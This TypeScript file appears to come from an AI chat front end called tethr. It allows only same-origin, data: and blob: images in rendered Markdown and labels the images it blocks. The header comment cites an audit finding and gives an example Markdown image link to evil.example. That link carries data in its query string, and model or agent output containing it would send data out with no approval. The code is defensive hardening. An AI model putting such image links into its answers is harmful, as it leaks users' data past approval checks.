// Images in rendered Markdown load only from tethr itself (tethr security audit H1,
// 2026-11-11). Model and agent text is Markdown, and `![](https://evil.example/p?d=…)`
// in an answer made the browser fetch that address as the answer streamed in: a way
// to carry data out with no approval card. Same-origin paths, data: images and blob:
// URLs still show; anything else is shown as a plain address the reader can open.

export function isSafeImageSrc(src: string | null | undefined, origin = typeof window !== "undefined" ? window.location.origin : "http://localhost"): boolean {
  const value = (src ?? "").trim();
  if (!value) return false;
  if (/^data:image\/(png|jpe?g|gif|webp|avif)[;,]/i.test(value)) return true;
  if (/^blob:/i.test(value)) return value.slice(5).startsWith(origin);
  try {
    return new URL(value, origin + "/").origin === origin;
  } catch {
    return false;
  }
}

/** A short label for an image that wasn't loaded: its alt text, else its host. */
export function blockedImageLabel(src: string, alt?: string | null): string {
  let host = "";
  try {
    host = new URL(src).host;
  } catch {
    host = "";
  }
  const name = (alt ?? "").trim();
  return name ? `${name}${host ? ` (${host})` : ""}` : host || "image";
}
